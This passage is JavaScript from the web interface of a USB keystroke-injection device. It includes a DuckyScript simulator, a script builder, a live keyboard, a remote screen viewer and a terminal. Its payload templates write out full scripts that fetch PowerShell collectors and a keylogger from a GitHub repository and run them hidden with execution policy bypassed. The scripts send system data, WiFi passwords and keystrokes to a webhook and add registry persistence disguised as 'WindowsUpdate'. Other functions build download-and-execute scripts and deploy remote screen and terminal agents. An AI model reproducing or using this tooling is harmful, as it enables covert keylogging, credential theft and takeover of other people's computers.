    const trimmed = line.trim();
    const parts = trimmed.split(/\s+/);
    const cmd = parts[0].toUpperCase();
    const arg = trimmed.substring(cmd.length).trim();
    return { cmd, arg, raw: trimmed };
  });
}

function simGetSpeed() {
  return parseInt($('simSpeed')?.value || '2');
}

function simDelay(ms) {
  return new Promise(r => {
    const actual = Math.max(ms / simGetSpeed(), 30);
    const id = setTimeout(r, actual);
    if (simAbort) { clearTimeout(id); r(); }
  });
}

async function simulatePayload() {
  const script = $('editor').value.trim();
  if (!script) { toast('No script to simulate', 'warn'); return; }
  if (simRunning) return;

  simRunning = true;
  simAbort = false;
  $('simOverlay').style.display = 'flex';
  const content = $('simContent');
  const cmdEl = $('simCmd');
  const counterEl = $('simCounter');
  const progressEl = $('simProgress');
  content.innerHTML = '';

  const commands = parseDucky(script);
  const total = commands.length;

  for (let i = 0; i < commands.length; i++) {
    if (simAbort) break;
    const { cmd, arg, raw } = commands[i];
    counterEl.textContent = `${i + 1} / ${total}`;
    progressEl.style.width = ((i + 1) / total * 100) + '%';
    cmdEl.textContent = raw;

    switch (cmd) {
      case 'REM':
        content.innerHTML += `<div class="sim-comment">// ${escHtml(arg)}</div>`;
        await simDelay(300);
        break;

      case 'DELAY':
      case 'DEFAULTDELAY':
      case 'DEFAULT_DELAY': {
        const ms = parseInt(arg) || 500;
        const delayEl = document.createElement('span');
        delayEl.className = 'sim-delay';
        content.appendChild(delayEl);
        content.appendChild(document.createElement('br'));
        // Countdown
        const steps = 20;
        const stepMs = ms / steps;
        for (let s = steps; s >= 0; s--) {
          if (simAbort) break;
          delayEl.textContent = `⏱ DELAY ${Math.round(s * stepMs)}ms`;
          await simDelay(stepMs);
        }
        delayEl.textContent = `⏱ DELAY ${ms}ms ✓`;
        break;
      }

      case 'STRING':
      case 'PRINT':
      case 'PRINTLN': {
        const text = arg;
        for (let c = 0; c < text.length; c++) {
          if (simAbort) break;
          content.innerHTML += escHtml(text[c]);
          content.scrollTop = content.scrollHeight;
          await simDelay(30 + Math.random() * 20);
        }
        if (cmd === 'PRINTLN' || cmd === 'STRING') {
          // Don't add newline for STRING, only PRINTLN
        }
        break;
      }

      case 'ENTER':
      case 'RETURN':
        content.innerHTML += `<span class="sim-newline">↵</span>\n`;
        await simDelay(100);
        break;

      case 'GUI':
      case 'WINDOWS':
      case 'COMMAND': {
        const keyCombo = cmd + (arg ? ' ' + arg : '');
        content.innerHTML += `<span class="sim-badge">${escHtml(keyCombo)}</span>`;
        // Show OS-appropriate window hint
        if (arg.toLowerCase() === 'r') {
          content.innerHTML += `\n<div class="sim-window"><div class="sim-window-title">▸ Run Dialog</div>Windows + R → Run</div>`;
        } else if (arg.toLowerCase() === 'space') {
          content.innerHTML += `\n<div class="sim-window"><div class="sim-window-title">▸ Spotlight / Search</div>⌘ Space → Spotlight Search</div>`;
        }
        content.innerHTML += '\n';
        await simDelay(400);
        break;
      }

      case 'CTRL':
      case 'ALT':
      case 'SHIFT': {
        const keyCombo = cmd + (arg ? ' ' + arg : '');
        content.innerHTML += `<span class="sim-badge">${escHtml(keyCombo)}</span>\n`;
        if (cmd === 'CTRL' && arg.toUpperCase().includes('ALT') && arg.toLowerCase().includes('t')) {
          content.innerHTML += `<div class="sim-window"><div class="sim-window-title">▸ Terminal</div>Ctrl+Alt+T → Open Terminal</div>`;
        }
        await simDelay(300);
        break;
      }

      case 'TAB':
      case 'SPACE':
      case 'ESCAPE':
      case 'ESC':
      case 'DELETE':
      case 'BACKSPACE':
      case 'CAPSLOCK':
      case 'UPARROW':
      case 'DOWNARROW':
      case 'LEFTARROW':
      case 'RIGHTARROW':
      case 'UP':
      case 'DOWN':
      case 'LEFT':
      case 'RIGHT':
      case 'HOME':
      case 'END':
      case 'PAGEUP':
      case 'PAGEDOWN':
      case 'INSERT':
      case 'MENU':
      case 'APP':
      case 'BREAK':
      case 'PAUSE':
      case 'NUMLOCK':
      case 'SCROLLLOCK':
      case 'PRINTSCREEN':
        content.innerHTML += `<span class="sim-badge">${escHtml(cmd)}</span>\n`;
        await simDelay(200);
        break;

      case 'REPEAT': {
        const count = parseInt(arg) || 1;
        content.innerHTML += `<span class="sim-delay">🔁 REPEAT ×${count}</span>\n`;
        await simDelay(200 * count);
        break;
      }

      default:
        // F-keys or unknown
        if (cmd.match(/^F\d{1,2}$/)) {
          content.innerHTML += `<span class="sim-badge">${escHtml(cmd)}</span>\n`;
          await simDelay(200);
        } else {
          content.innerHTML += `<span class="sim-badge">${escHtml(raw)}</span>\n`;
          await simDelay(200);
        }
    }

    content.scrollTop = content.scrollHeight;
  }

  if (!simAbort) {
    content.innerHTML += `\n<span class="sim-delay" style="color:var(--g)">✓ Simulation Complete</span>`;
    cmdEl.textContent = 'Done';
    progressEl.style.width = '100%';
  }
  simRunning = false;
}

function stopSimulator() {
  simAbort = true;
  simRunning = false;
  $('simOverlay').style.display = 'none';
}

// ═══════════════════════════════════════════════════
//  SCRIPT CONSTRUCTOR
// ═══════════════════════════════════════════════════
//  SCRIPT CONSTRUCTOR
// ═══════════════════════════════════════════════════

function scSetOS(os, btn) {
  scOS = os;
  document.querySelectorAll('.sc-os-btn').forEach(b => b.classList.remove('active'));
  btn.classList.add('active');
}

function scShowForm(name) {
  // Hide all forms
  document.querySelectorAll('#scFormArea .sc-form').forEach(f => f.style.display = 'none');
  // Show the requested one
  const form = $('scf-' + name);
  if (form) {
    form.style.display = 'block';
    // Focus the first input in the form
    const inp = form.querySelector('input[type=text],input[type=url]');
    if (inp) setTimeout(() => inp.focus(), 100);
  }
}

function scAppend(line) {
  const out = $('scOutput');
  if (out.value && !out.value.endsWith('\n')) out.value += '\n';
  out.value += line;
  $('scLineCount').textContent = out.value.split('\n').filter(l => l.trim()).length + ' lines';
  out.scrollTop = out.scrollHeight;
}

function scQuick(cmd) {
  scAppend(cmd);
  toast('Added: ' + cmd, 'ok', 1000);
}

function scAddText() {
  const val = $('scTextInput').value;
  if (!val) { toast('Enter text first', 'warn'); return; }
  scAppend('STRING ' + val);
  $('scTextInput').value = '';
  toast('Added STRING', 'ok', 1000);
}

function scAddRem() {
  const val = $('scRemInput').value;
  if (!val) { toast('Enter comment', 'warn'); return; }
  scAppend('REM ' + val);
  $('scRemInput').value = '';
}

function scAddUrl() {
  const url = $('scUrlInput').value;
  if (!url || url === 'https://') { toast('Enter a URL', 'warn'); return; }
  const s = 'REM Open URL\nDELAY 500\nGUI r\nDELAY 600\nSTRING ' + url + '\nENTER';
  scAppend(s);
  $('scUrlInput').value = '';
  toast('Added Open URL', 'ok', 1000);
}

function scAddDownload() {
  const url = $('scDlUrl').value;
  const name = $('scDlName').value || 'downloaded_file';
  if (!url || url === 'https://') { toast('Enter download URL', 'warn'); return; }
  const s = 'REM Download & Execute\nDELAY 500\nGUI r\nDELAY 600\nSTRING powershell\nENTER\nDELAY 800\nSTRING Invoke-WebRequest -Uri "' + url + '" -OutFile "$env:TEMP\\' + name + '"\nENTER';
  scAppend(s);
  $('scDlUrl').value = '';
  $('scDlName').value = '';
  toast('Added Download', 'ok', 1000);
}

function scSetCmdType(type, btn) {
  scCmdType = type;
  document.querySelectorAll('#scCmdChoices .sc-choice').forEach(b => b.classList.remove('active'));
  btn.classList.add('active');
}

function scAddCmd() {
  const type = scCmdType;
  const cmd = $('scCmdInput').value;
  if (!cmd) { toast('Enter a command', 'warn'); return; }

  let s = '';
  if (type === 'run') {
    s = 'REM Run\nDELAY 500\nGUI r\nDELAY 600\nSTRING ' + cmd + '\nENTER';
  } else if (type === 'powershell') {
    s = 'REM PowerShell\nDELAY 500\nGUI r\nDELAY 600\nSTRING powershell -w hidden -c "' + cmd + '"\nENTER';
  } else if (type === 'powershell_admin') {
    s = 'REM PS Admin\nDELAY 500\nGUI x\nDELAY 400\nSTRING a\nDELAY 1000\nLEFTARROW\nENTER\nDELAY 1200\nSTRING ' + cmd + '\nENTER';
  } else if (type === 'cmd') {
    s = 'REM CMD\nDELAY 500\nGUI r\nDELAY 600\nSTRING cmd\nENTER\nDELAY 600\nSTRING ' + cmd + '\nENTER';
  } else if (type === 'cmd_admin') {
    s = 'REM CMD Admin\nDELAY 500\nGUI x\nDELAY 400\nSTRING a\nDELAY 800\nLEFTARROW\nENTER\nDELAY 1000\nSTRING ' + cmd + '\nENTER';
  } else if (type === 'terminal') {
    s = 'REM Terminal\nDELAY 500\nGUI SPACE\nDELAY 600\nSTRING Terminal\nENTER\nDELAY 800\nSTRING ' + cmd + '\nENTER';
  }
  scAppend(s);
  $('scCmdInput').value = '';
  toast('Added Command', 'ok', 1000);
}

function scClear() {
  $('scOutput').value = '';
  $('scLineCount').textContent = '0 lines';
}

function scToEditor() {
  const script = $('scOutput').value.trim();
  if (!script) { toast('Build a script first', 'warn'); return; }
  $('editor').value = script;
  updateLines();
  localStorage.setItem('gc_script', script);
  closeTool('constructor');
  goPage('scripts', document.querySelectorAll('.nav-item')[0]);
  toast('Script sent to editor');
}

// ═══════════════════════════════════════════════════
//  PAYLOAD TEMPLATES
// ═══════════════════════════════════════════════════

var tpSelected = 'sysinfo';

function tpSelectTemplate(id, btn) {
  tpSelected = id;
  document.querySelectorAll('#tpChoices .sc-choice').forEach(b => b.classList.remove('active'));
  if (btn) btn.classList.add('active');

  const desc = $('tpDesc');
  if (id === 'sysinfo') {
    desc.textContent = 'Collects hardware, OS, and user information and sends it to a webhook.';
  } else if (id === 'processes') {
    desc.textContent = 'Collects running processes, services, and installed programs and sends them to your webhook.';
  } else if (id === 'network') {
    desc.textContent = 'Collects WiFi passwords, IP configuration, DNS, and ARP tables and sends them to your webhook.';
  } else if (id === 'keylogger_full') {
    desc.textContent = 'Runs a persistent background keylogger that captures and reports all keystrokes.';
  } else if (id === 'persistence') {
    desc.textContent = 'Ensures the keylogger is installed and adds it to the Windows Registry for boot persistence.';
  } else if (id === 'suite') {
    desc.textContent = 'The full arsenal: downloads and runs all collectors (SysInfo, Network, Processes), installs the keylogger, and sets up persistence.';
  } else if (id === 'remove') {
    desc.textContent = 'Stops all active keylogger jobs, removes registry persistence, and deletes all temporary script files.';
  }
}

function tpGenerate() {
  const webhook = $('tpWebhookUrl').value.trim();
  if (!webhook) { toast('Enter a Webhook URL', 'warn'); return; }

  let script = '';
  if (tpSelected === 'sysinfo') {
    script = `REM System Info Collector - Hardware, OS, Users

DELAY 3000
GUI r
DELAY 1000
STRING powershell
DELAY 1000
ENTER
DELAY 1000

REM Download and run system info collector
STRING curl -o "$env:TEMP\\sysinfo.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/sysinfo.ps1"
DELAY 1000
ENTER
DELAY 2000

STRING powershell -ExecutionPolicy Bypass -File "$env:TEMP\\sysinfo.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 3000

STRING Write-Host "System Info Collected!" -ForegroundColor Green
DELAY 1000
ENTER
DELAY 1000

STRING exit
DELAY 1000
ENTER`;
  } else if (tpSelected === 'processes') {
    script = `REM Processes & Files Collector - Running processes, services, installed programs

DELAY 3000
GUI r
DELAY 1000
STRING powershell
DELAY 1000
ENTER
DELAY 1000

REM Download and run process collector
STRING curl -o "$env:TEMP\\process.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/process.ps1"
DELAY 1000
ENTER
DELAY 2000

STRING powershell -ExecutionPolicy Bypass -File "$env:TEMP\\process.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 3000

STRING Write-Host "Process Info Collected!" -ForegroundColor Green
DELAY 1000
ENTER
DELAY 1000

STRING exit
DELAY 1000
ENTER`;
  } else if (tpSelected === 'network') {
    script = `REM Network & WiFi Info Collector - WiFi passwords, IP, DNS, ARP

DELAY 3000
GUI r
DELAY 1000
STRING powershell
DELAY 1000
ENTER
DELAY 1000

REM Download and run network collector
STRING curl -o "$env:TEMP\\network.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/network.ps1"
DELAY 1000
ENTER
DELAY 2000

STRING powershell -ExecutionPolicy Bypass -File "$env:TEMP\\network.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 3000

STRING Write-Host "Network Info Collected!" -ForegroundColor Green
DELAY 1000
ENTER
DELAY 1000

STRING exit
DELAY 1000
ENTER`;
  } else if (tpSelected === 'keylogger_full') {
    script = `REM Keylogger Only - Runs forever, captures keystrokes

DELAY 3000
GUI r
DELAY 1000
STRING powershell
DELAY 1000
ENTER
DELAY 1000

REM Download keylogger
STRING curl -o "$env:TEMP\\keylogger.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/keylogger.ps1"
DELAY 1000
ENTER
DELAY 2000

REM Run keylogger in background (hidden)
STRING powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File "$env:TEMP\\keylogger.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 2000

STRING Write-Host "Keylogger Running!" -ForegroundColor Green
DELAY 1000
ENTER
DELAY 1000

STRING exit
DELAY 1000
ENTER`;
  } else if (tpSelected === 'persistence') {
    script = `REM Add Persistence - Makes keylogger start on boot

DELAY 3000
GUI r
DELAY 1000
STRING powershell
DELAY 1000
ENTER
DELAY 1000

REM Ensure keylogger exists first
STRING if (!(Test-Path "$env:TEMP\\keylogger.ps1")) { curl -o "$env:TEMP\\keylogger.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/keylogger.ps1" }
DELAY 1000
ENTER
DELAY 2000

REM Add to Registry
STRING reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsUpdate /t REG_SZ /d "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File \`"$env:TEMP\\keylogger.ps1\`" -webhookUrl ${webhook}" /f
DELAY 1000
ENTER
DELAY 2000

STRING Write-Host "Persistence Added! Keylogger will start on boot." -ForegroundColor Green
DELAY 1000
ENTER
DELAY 1000

STRING exit
DELAY 1000
ENTER`;
  } else if (tpSelected === 'suite') {
    script = `REM Complete Suite - Runs all collectors + keylogger + persistence

DELAY 3000
GUI r
DELAY 1000
STRING powershell
DELAY 1000
ENTER
DELAY 1000

REM Create directory
STRING mkdir $env:TEMP\\logger -Force
DELAY 1000
ENTER
DELAY 500

REM Download all scripts
STRING curl -o "$env:TEMP\\logger\\sysinfo.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/sysinfo.ps1"
DELAY 1000
ENTER
DELAY 500

STRING curl -o "$env:TEMP\\logger\\network.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/network.ps1"
DELAY 1000
ENTER
DELAY 500

STRING curl -o "$env:TEMP\\logger\\process.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/process.ps1"
DELAY 1000
ENTER
DELAY 500

STRING curl -o "$env:TEMP\\logger\\keylogger.ps1" "https://raw.githubusercontent.com/gamkers/insta-shares/main/keylogger/keylogger.ps1"
DELAY 1000
ENTER
DELAY 500

REM Run collectors
STRING powershell -ExecutionPolicy Bypass -File "$env:TEMP\\logger\\sysinfo.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 2000

STRING powershell -ExecutionPolicy Bypass -File "$env:TEMP\\logger\\network.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 2000

STRING powershell -ExecutionPolicy Bypass -File "$env:TEMP\\logger\\process.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 2000

REM Add persistence
STRING reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsUpdate /t REG_SZ /d "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File \`"$env:TEMP\\logger\\keylogger.ps1\`" -webhookUrl ${webhook}" /f
DELAY 1000
ENTER
DELAY 2000

REM Start keylogger
STRING powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File "$env:TEMP\\logger\\keylogger.ps1" -webhookUrl "${webhook}"
DELAY 1000
ENTER
DELAY 2000

STRING Write-Host "Complete Suite Deployed!" -ForegroundColor Green
DELAY 1000
ENTER
DELAY 1000

STRING exit
DELAY 1000
ENTER`;
  } else if (tpSelected === 'remove') {
    script = `REM Remove Everything - Stop keylogger and delete files

DELAY 3000
GUI r
DELAY 1000
STRING powershell
DELAY 1000
ENTER
DELAY 1000

REM Stop keylogger job
STRING Get-Job | Stop-Job -Force; Get-Job | Remove-Job -Force
DELAY 1000
ENTER
DELAY 1000

REM Remove Registry persistence
STRING reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsUpdate /f
DELAY 1000
ENTER
DELAY 1000

REM Kill hidden PowerShell processes
STRING Get-Process powershell | Where-Object { $_.StartTime -gt (Get-Date).AddHours(-1) } | Stop-Process -Force
DELAY 1000
ENTER
DELAY 1000

REM Delete script files
STRING Remove-Item "$env:TEMP\\logger" -Recurse -Force -ErrorAction SilentlyContinue
DELAY 1000
ENTER
DELAY 500

STRING Remove-Item "$env:TEMP\\*.ps1" -Force -ErrorAction SilentlyContinue
DELAY 1000
ENTER
DELAY 500

STRING Write-Host "All components removed!" -ForegroundColor Green
DELAY 1000
ENTER
DELAY 1000

STRING exit
DELAY 1000
ENTER`;
  }

  $('tpOutput').value = script;
  $('tpOutputCard').style.display = 'block';
  toast('Template generated ✓');
}

function tpToEditor() {
  const script = $('tpOutput').value.trim();
  if (!script) return;
  $('editor').value = script;
  updateLines();
  localStorage.setItem('gc_script', script);
  closeTool('templates');
  goPage('scripts', document.querySelectorAll('.nav-item')[0]);
  toast('Template sent to editor');
}

function tpClear() {
  $('tpOutput').value = '';
  $('tpOutputCard').style.display = 'none';
}

// ═══════════════════════════════════════════════════
//  LIVE KEYBOARD
// ═══════════════════════════════════════════════════

var kbCapsState = 0; // 0 = lowercase, 1 = single shift, 2 = caps lock ON
var lastCapsTapTime = 0;

function kbToggleCaps() {
  const now = Date.now();
  if (now - lastCapsTapTime < 350) {
    // Instant double tap -> Caps Lock Locked ON
    kbCapsState = 2;
  } else {
    // Single tap -> toggle between Shift (1) and Off (0)
    kbCapsState = (kbCapsState === 0) ? 1 : 0;
  }
  lastCapsTapTime = now;
  updateKeyboardKeyCasing();
}

function updateKeyboardKeyCasing() {
  const isCapsOn = kbCapsState > 0;
  const capsEl = $('kbCaps');
  const shiftEl = $('kbShift');

  if (capsEl) {
    capsEl.classList.toggle('active', kbCapsState === 2);
    capsEl.textContent = kbCapsState === 2 ? 'CAPS 🔒' : 'CAPS';
  }
  if (shiftEl) {
    shiftEl.classList.toggle('active', kbCapsState === 1);
  }

  // Update visual key labels on letter buttons
  document.querySelectorAll('.kb-letter').forEach(btn => {
    const origKey = btn.getAttribute('data-key') || btn.textContent.toLowerCase();
    btn.textContent = isCapsOn ? origKey.toUpperCase() : origKey.toLowerCase();
  });
}

function kbToggle(mod) {
  kbActiveMods[mod] = !kbActiveMods[mod];
  if (mod === 'shift') {
    // Sync kbCapsState with shift state (1 = shift on, 0 = shift off)
    if (kbActiveMods.shift) {
      kbCapsState = 1;
    } else {
      // Only clear if not in caps lock mode (state 2)
      if (kbCapsState === 1) kbCapsState = 0;
    }
    updateKeyboardKeyCasing();
  }
  const el = $(`kb${mod.charAt(0).toUpperCase() + mod.slice(1)}`);
  if (el) el.classList.toggle('active', kbActiveMods[mod]);
}

function kbKey(key) {
  let script = '';
  // Snapshot shift state at the moment of key press
  const shiftOn = kbActiveMods.shift || (kbCapsState > 0);

  let processedKey = key;
  if (shiftOn && SHIFT_SYMBOL_MAP[key]) {
    // Number/symbol key → shifted symbol
    processedKey = SHIFT_SYMBOL_MAP[key];
  } else if (key.length === 1 && /[a-zA-Z]/.test(key)) {
    // Letter key → uppercase or lowercase
    processedKey = shiftOn ? key.toUpperCase() : key.toLowerCase();
  }

  let mods = [];
  if (kbActiveMods.ctrl) mods.push('CTRL');
  if (kbActiveMods.alt) mods.push('ALT');
  if (kbActiveMods.gui) mods.push('GUI');

  if (mods.length > 0) {
    script = mods.join(' ') + ' ' + (processedKey.length === 1 ? processedKey : processedKey.toUpperCase());
    // Reset all modifiers after combo
    kbActiveMods = { shift: false, ctrl: false, alt: false, gui: false };
    kbCapsState = 0;
    updateKeyboardKeyCasing();
    ['Ctrl', 'Alt', 'Shift', 'Gui'].forEach(m => {
      const el = $(`kb${m}`);
      if (el) el.classList.remove('active');
    });
  } else {
    if (processedKey.length === 1) {
      script = 'STRING ' + processedKey;
    } else {
      script = processedKey.toUpperCase();
    }
  }

  // Single-tap shift auto-reverts after one keypress (not caps lock mode=2)
  if (kbCapsState === 1) {
    kbCapsState = 0;
    kbActiveMods.shift = false;
    updateKeyboardKeyCasing();
    const el = $('kbShift');
    if (el) el.classList.remove('active');
  }

  $('kbStatus').textContent = 'Sending: ' + script + (shiftOn ? ' [SHIFT]' : '');
  deviceFetch('/', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'duckyscript=' + encodeURIComponent(script)
  }).then(() => {
    setTimeout(() => { if ($('kbStatus')) $('kbStatus').textContent = 'Ready.'; }, 500);
    if (typeof kbScreenKick === 'function') kbScreenKick();
  });
}

function kbMacro(m) {
  $('kbStatus').textContent = 'Executing macro...';
  deviceFetch('/', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'duckyscript=' + encodeURIComponent(m)
  }).then(() => {
    setTimeout(() => { if ($('kbStatus')) $('kbStatus').textContent = 'Ready.'; }, 800);
    if (typeof kbScreenKick === 'function') kbScreenKick();
  });
}

// ═══════════════════════════════════════════════════
//  🖥️ LIVE TARGET SCREEN (KVM — screenshot on action)
// ═══════════════════════════════════════════════════
var kbScrSeq = -1, kbScrTimer = null, kbScrPollT = null, kbScrLive = true, kbScrBusy = false;

function kbScrReload(seq) {
  var img = $('kbScreen'); if (!img) return;
  img.onload = function () {
    img.style.display = 'block';
    var w = $('kbScreenWrap'); if (w) w.classList.add('shown');   // reveal box only once a frame arrives
    var h = $('kbScreenHint'); if (h) h.style.display = 'none';
  };
  img.src = BASE() + '/screen.jpg?' + seq;
}
function kbScrSetDot(cdcOn) {
  var d = $('kbScreenDot'); if (!d) return;
  d.classList.toggle('live', !!(kbScrLive && cdcOn));
}
function kbScrPoll(n) {
  fetch(BASE() + '/screen/seq', { cache: 'no-store' })
    .then(function (r) { return r.json(); })
    .then(function (s) {
      kbScrSetDot(s.cdc);
      if (s.seq !== kbScrSeq) { kbScrSeq = s.seq; kbScrReload(s.seq); kbScrBusy = false; return; }
      if (n > 0) { kbScrPollT = setTimeout(function () { kbScrPoll(n - 1); }, 150); }
      else { kbScrBusy = false; }
    })
    .catch(function () { kbScrBusy = false; });
}
function kbScrGrab() {
  if (kbScrBusy) return;
  kbScrBusy = true;
  fetch(BASE() + '/screen/grab', { method: 'POST' })
    .then(function () { setTimeout(function () { kbScrPoll(20); }, 220); })
    .catch(function () { kbScrBusy = false; });
}
function kbScrTick() {
  var p = $('tool-keyboard');
  if (!p || !p.classList.contains('open') || !kbScrLive) return;
  kbScrGrab();
}
function kbScreenStart() {
  kbScrLive = true;
  var b = $('kbScreenLive'); if (b) b.textContent = '⏸ Pause';
  if (!kbScrTimer) kbScrTimer = setInterval(kbScrTick, 1000);
  kbScrGrab();
  if (typeof cdcLoadStatus === 'function') cdcLoadStatus();
}
function kbScreenStop() {
  if (kbScrTimer) { clearInterval(kbScrTimer); kbScrTimer = null; }
  if (kbScrPollT) { clearTimeout(kbScrPollT); kbScrPollT = null; }
  kbScrBusy = false;
}
function kbScreenToggleLive() {
  kbScrLive = !kbScrLive;
  var b = $('kbScreenLive'); if (b) b.textContent = kbScrLive ? '⏸ Pause' : '▶ Live';
  if (!kbScrLive) kbScrSetDot(false);
  if (kbScrLive) kbScrGrab();
}
function kbScreenGrabNow() { kbScrSeq = -1; kbScrGrab(); }
function kbScreenKick() {
  var p = $('tool-keyboard');
  if (p && p.classList.contains('open') && kbScrLive) setTimeout(kbScrGrab, 350);
}
function kbScreenFull() {
  var img = $('kbScreen');
  if (img && img.requestFullscreen) img.requestFullscreen().catch(function () {});
}
function kbDeployAgent() { deployAgentPicker('screen'); }   // screen-view button → screen agent

// ── Agent deploy: pick the target OS ──────────────────────────────────────
// Separate screen + terminal agents; only one runs at a time. The firmware sends
// QUIT to any running agent before launching the new one, so starting the terminal
// stops the screen stream (and vice versa).
var gcDeployMode = 'screen';        // 'screen' or 'term' — set by whichever Deploy button opened this
function deployAgentPicker(mode) {
  gcDeployMode = (mode === 'term') ? 'term' : 'screen';
  if (gcDeployMode === 'term' && typeof kbScrLive !== 'undefined') kbScrLive = false;  // stop screen loop
  var isTerm = gcDeployMode === 'term';
  var old = document.getElementById('gcDeployModal'); if (old) old.remove();
  var m = document.createElement('div');
  m.id = 'gcDeployModal';
  m.style.cssText = 'position:fixed;inset:0;z-index:100000;display:flex;align-items:center;justify-content:center;background:rgba(0,0,0,.55);backdrop-filter:blur(4px)';
  m.innerHTML =
    '<div class="card" style="max-width:460px;width:92%;padding:18px">' +
      '<div class="card-head" style="display:flex;justify-content:space-between;align-items:center;margin:0">Deploy ' + (isTerm ? 'Terminal' : 'Screen') + ' agent — target OS<button class="btn btn-ghost btn-sm" onclick="gcDeployClose()">✕</button></div>' +
      '<p class="input-hint" style="margin:8px 0 14px">Starting the ' + (isTerm ? 'Terminal' : 'Screen') + ' agent stops the ' + (isTerm ? 'Screen' : 'Terminal') + ' agent — only one runs at a time.</p>' +
      '<div style="display:flex;flex-direction:column;gap:8px">' +
        '<button class="btn btn-primary" onclick="gcDeployWin()">Windows — auto-deploy via HID</button>' +
        '<button class="btn btn-outline" onclick="gcDeployUnix(\'macOS\')">macOS — auto-deploy via HID</button>' +
        '<button class="btn btn-outline" onclick="gcDeployUnix(\'Linux\')">Linux — auto-deploy via HID</button>' +
      '</div>' +
      '<div id="gcDeployCmd" style="display:none;margin-top:14px"></div>' +
    '</div>';
  document.body.appendChild(m);
  m.addEventListener('click', function (e) { if (e.target === m) gcDeployClose(); });
}
function gcDeployClose() { var m = document.getElementById('gcDeployModal'); if (m) m.remove(); }
function gcAfterDeploy() {
  // Only the screen agent produces frames — don't poke the screen loop for a terminal deploy.
  if (gcDeployMode === 'screen') {
    if (typeof kbScrLive !== 'undefined') kbScrLive = true;
    if (typeof kbScrGrab === 'function') setTimeout(kbScrGrab, 16000);
  }
}
function gcDeployWin() {
  if ($('kbStatus')) $('kbStatus').textContent = 'Deploying agent — keep the target window focused…';
  deviceFetch('/deploy/win?mode=' + gcDeployMode, { method: 'POST' }).then(function () {
    if ($('kbStatus')) $('kbStatus').textContent = 'Agent deploy sent. Watch the target.';
    gcAfterDeploy();
  }).catch(function () {});
  gcDeployClose();
}
function gcDeployUnix(os) {
  var ep = (os === 'macOS') ? '/deploy/mac' : '/deploy/linux';
  var box = document.getElementById('gcDeployCmd');
  var note = (os === 'macOS')
    ? 'Opening Terminal via Spotlight and launching the agent. Approve the Terminal / Screen-Recording prompts if macOS asks. First run installs Python deps, so give it a moment.'
    : 'Opening a terminal (Ctrl+Alt+T) and launching the agent. If no terminal opens, focus one yourself and hit Deploy again. First run installs Python deps. Screen capture needs a desktop; the terminal works headless.';
  if (box) {
    box.style.display = 'block';
    box.innerHTML = '<p class="input-hint" style="margin:0">' + note + '</p>';
  }
  if ($('kbStatus')) $('kbStatus').textContent = 'Deploying ' + os + ' agent…';
  deviceFetch(ep + '?mode=' + gcDeployMode, { method: 'POST' }).then(function () {
    if ($('kbStatus')) $('kbStatus').textContent = os + ' agent deploy sent — watch the target.';
    gcAfterDeploy();
  }).catch(function () {});
  setTimeout(gcDeployClose, 1400);
}

function termFull() {
  var el = $('termCard'); if (!el) return;
  if (el.requestFullscreen) el.requestFullscreen().catch(function () {});
  else if (el.webkitRequestFullscreen) el.webkitRequestFullscreen();
}

// ═══════════════════════════════════════════════════
//  🔌 USB SERIAL (CDC) — Settings toggle
// ═══════════════════════════════════════════════════
async function cdcLoadStatus() {
  try {
    const j = await deviceGet('/usb/status');
    const t = $('cdcConsoleToggle'); if (t) t.checked = !!j.cdc_on;
    const s = $('cdcConsoleState'); if (s) s.textContent = j.cdc_on ? 'ON' : 'OFF';
    const dot = $('cdcTermDot'), txt = $('cdcTermTxt');
    if (dot) dot.style.background = j.cdc_connected ? 'var(--g)' : 'var(--dim2)';
    if (txt) txt.textContent = j.cdc_connected ? 'terminal linked' : 'no terminal';
  } catch (e) {}
}
function cdcSetConsole(on) {
  deviceFetch('/usb/cdc?on=' + (on ? 1 : 0), { method: 'POST' }).then(cdcLoadStatus, cdcLoadStatus);
}
window.addEventListener('load', function () {
  setTimeout(function () { if (typeof cdcLoadStatus === 'function') cdcLoadStatus(); }, 1500);
});

// ═══════════════════════════════════════════════════
//  🖳 TERMINAL — run commands on the target over serial
// ═══════════════════════════════════════════════════
var termSeq = -1, termPollT = null, termBusy = false, termHist = [], termHistI = 0;
function termOutEl() { return $('termOut'); }
function termAppend(txt) { var e = termOutEl(); if (!e) return; e.textContent += txt; e.scrollTop = e.scrollHeight; }
function termClear() { var e = termOutEl(); if (e) e.textContent = ''; }
function termSetDot(on) { var d = $('termDot'); if (d) d.classList.toggle('live', !!on); }
function termFetchOut() {
  fetch(BASE() + '/term/out', { cache: 'no-store' })
    .then(function (r) { return r.text(); })
    .then(function (t) { if (t && t.length) termAppend(t.charAt(t.length - 1) === '\n' ? t : t + '\n'); })
    .catch(function () {});
}
function termPoll(n) {
  fetch(BASE() + '/term/seq', { cache: 'no-store' })
    .then(function (r) { return r.json(); })
    .then(function (s) {
      termSetDot(s.cdc);
      if (s.seq !== termSeq) { termSeq = s.seq; termFetchOut(); termBusy = false; return; }
